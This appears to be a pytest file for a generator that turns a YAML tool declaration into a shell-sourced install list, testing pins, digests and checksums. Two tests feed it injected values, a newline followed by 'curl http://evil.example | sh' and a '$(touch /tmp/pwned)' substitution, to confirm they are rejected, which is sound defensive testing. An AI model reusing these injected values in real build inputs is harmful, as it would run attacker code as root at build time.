"""The tools image's install list is generated from external-tools.yaml: a committed list
that disagrees with the declaration fails here (and in CI), so the image can never install a
pin core does not declare, or a declared pin the image silently drops."""

from __future__ import annotations

import importlib.util
import sys
from pathlib import Path
from typing import Any

import pytest

ROOT = Path(__file__).parents[2]
GENERATOR = ROOT / "tools" / "gen_install_list.py"
LIST = ROOT / "tools" / "install.list"

_ROW = "  - name: {name}\n    expected: '{pin}'{extra}\n"
FULL_ROWS = "".join(
    _ROW.format(name=name, pin=f"1.0.{index}", extra="")
    for index, name in enumerate(
        (
            "opengrep",
            "gitleaks",
            "syft",
            "grype",
            "cosign",
            "govulncheck",
            "skopeo",
            "yara",
            "pip-audit",
            "go",
        )
    )
)


@pytest.fixture(scope="module")
def generator() -> Any:
    spec = importlib.util.spec_from_file_location("gen_install_list", GENERATOR)
    assert spec is not None and spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = module
    spec.loader.exec_module(module)
    return module


def written(tmp_path: Path, rows: str) -> Path:
    manifest = tmp_path / "external-tools.yaml"
    manifest.write_text(f"tools:\n{rows}", encoding="utf-8")
    return manifest


def test_the_committed_install_list_agrees_with_the_declaration(generator: Any) -> None:
    assert LIST.read_text(encoding="utf-8") == "\n".join(generator.pin_lines())


def test_the_image_inventory_has_a_pin_for_every_tool_it_installs(
    generator: Any, tmp_path: Path
) -> None:
    # the declaration without a pin for an installed tool must fail, not fall back
    stripped = FULL_ROWS.replace(_ROW.format(name="gitleaks", pin="1.0.1", extra=""), "")
    with pytest.raises(SystemExit, match="gitleaks"):
        generator.pin_lines(written(tmp_path, stripped))


def test_a_declared_tool_the_image_never_named_fails_not_installs_silently(
    generator: Any, tmp_path: Path
) -> None:
    # a new declaration is a decision: name it in the image's inventory or leave it out
    rows = FULL_ROWS + _ROW.format(name="new-scanner", pin="1.0.0", extra="")
    with pytest.raises(SystemExit, match="new-scanner"):
        generator.pin_lines(written(tmp_path, rows))


def test_no_declaration_at_all_fails_not_an_empty_list(generator: Any, tmp_path: Path) -> None:
    with pytest.raises(SystemExit, match="no 'expected' pin for 'cosign'"):
        generator.pin_lines(written(tmp_path, ""))


def test_a_row_that_is_not_a_row_fails_with_a_reason_not_a_traceback(
    generator: Any, tmp_path: Path
) -> None:
    rows = "  - 'not a row'\n" + FULL_ROWS
    with pytest.raises(SystemExit, match="is not a declaration row"):
        generator.pin_lines(written(tmp_path, rows))


def test_a_row_without_a_name_fails_with_a_reason_not_a_traceback(
    generator: Any, tmp_path: Path
) -> None:
    rows = "  - expected: '1.0'\n" + FULL_ROWS
    with pytest.raises(SystemExit, match="is not a declaration row"):
        generator.pin_lines(written(tmp_path, rows))


def test_a_duplicate_name_fails_instead_of_silently_shadowing_a_pin(
    generator: Any, tmp_path: Path
) -> None:
    rows = FULL_ROWS + _ROW.format(name="go", pin="9.9.9", extra="")
    with pytest.raises(SystemExit, match="'go' is declared twice"):
        generator.pin_lines(written(tmp_path, rows))


def test_checksums_that_are_not_a_mapping_fail_with_a_reason(
    generator: Any, tmp_path: Path
) -> None:
    rows = FULL_ROWS.replace(
        _ROW.format(name="go", pin="1.0.9", extra=""),
        _ROW.format(name="go", pin="1.0.9", extra="\n    checksums: 'not a mapping'"),
    )
    with pytest.raises(SystemExit, match="'go' checksums are not a mapping"):
        generator.pin_lines(written(tmp_path, rows))


def test_a_row_that_carries_a_checksum_or_digest_reaches_the_list(
    generator: Any, tmp_path: Path
) -> None:
    # checksums/digests flow into the image's install list the moment the yaml carries them
    extra = (
        "\n    digest: 'sha256:" + "a1" * 32 + "'"
        "\n    checksums: {manylinux_x64: '" + "b2" * 32 + "'}"
    )
    rows = FULL_ROWS.replace(
        _ROW.format(name="gitleaks", pin="1.0.1", extra=""),
        _ROW.format(name="gitleaks", pin="8.30.1", extra=extra),
    )
    lines = generator.pin_lines(written(tmp_path, rows))
    assert "GITLEAKS_VERSION=8.30.1" in lines
    assert "GITLEAKS_DIGEST=sha256:" + "a1" * 32 in lines
    assert "GITLEAKS_SHA256_MANYLINUX_X64=" + "b2" * 32 in lines


VALID_DIGEST = "sha256:" + "c3" * 32
VALID_SHA256 = "d4" * 32


def test_a_pin_with_an_embedded_newline_fails_it_cannot_inject_a_source_line(
    generator: Any, tmp_path: Path
) -> None:
    # install.list is sourced by a root bash in the image stages and by CI: a newline in a
    # value would regenerate --check-identically and inject a shell line at build time
    rows = FULL_ROWS.replace(
        _ROW.format(name="gitleaks", pin="1.0.1", extra=""),
        '  - name: gitleaks\n    expected: "8.30.1\\ncurl http://evil.example | sh #"\n',
    )
    with pytest.raises(
        SystemExit, match=r"'gitleaks' 'expected'.*not a version the image can source"
    ):
        generator.pin_lines(written(tmp_path, rows))


def test_a_pin_with_shell_metacharacters_fails(generator: Any, tmp_path: Path) -> None:
    rows = FULL_ROWS.replace(
        _ROW.format(name="syft", pin="1.0.2", extra=""),
        _ROW.format(name="syft", pin="1.0$(touch /tmp/pwned)", extra=""),
    )
    with pytest.raises(SystemExit, match=r"'syft' 'expected'.*not a version the image can source"):
        generator.pin_lines(written(tmp_path, rows))


def test_a_digest_that_is_not_a_sha256_digest_fails(generator: Any, tmp_path: Path) -> None:
    rows = FULL_ROWS.replace(
        _ROW.format(name="grype", pin="1.0.3", extra=""),
        _ROW.format(name="grype", pin="1.0.3", extra="\n    digest: 'sha256:deadbeef'"),
    )
    with pytest.raises(SystemExit, match=r"'grype' 'digest'.*sha256:<64 hex characters>"):
        generator.pin_lines(written(tmp_path, rows))


def test_a_checksum_value_that_is_not_64_hex_characters_fails(
    generator: Any, tmp_path: Path
) -> None:
    rows = FULL_ROWS.replace(
        _ROW.format(name="yara", pin="1.0.7", extra=""),
        _ROW.format(name="yara", pin="1.0.7", extra="\n    checksums: {manylinux_x64: 'zz'}"),
    )
    with pytest.raises(SystemExit, match=r"'yara' checksum 'manylinux_x64'.*not 64 hex"):
        generator.pin_lines(written(tmp_path, rows))


def test_a_checksum_key_that_is_not_a_bare_word_fails(generator: Any, tmp_path: Path) -> None:
    rows = FULL_ROWS.replace(
        _ROW.format(name="cosign", pin="1.0.4", extra=""),
        "  - name: cosign\n    expected: '1.0.4'\n"
        "    checksums: {'manylinux/x64': '" + VALID_SHA256 + "'}\n",
    )
    with pytest.raises(SystemExit, match=r"'cosign' checksum key 'manylinux/x64'.*bare"):
        generator.pin_lines(written(tmp_path, rows))
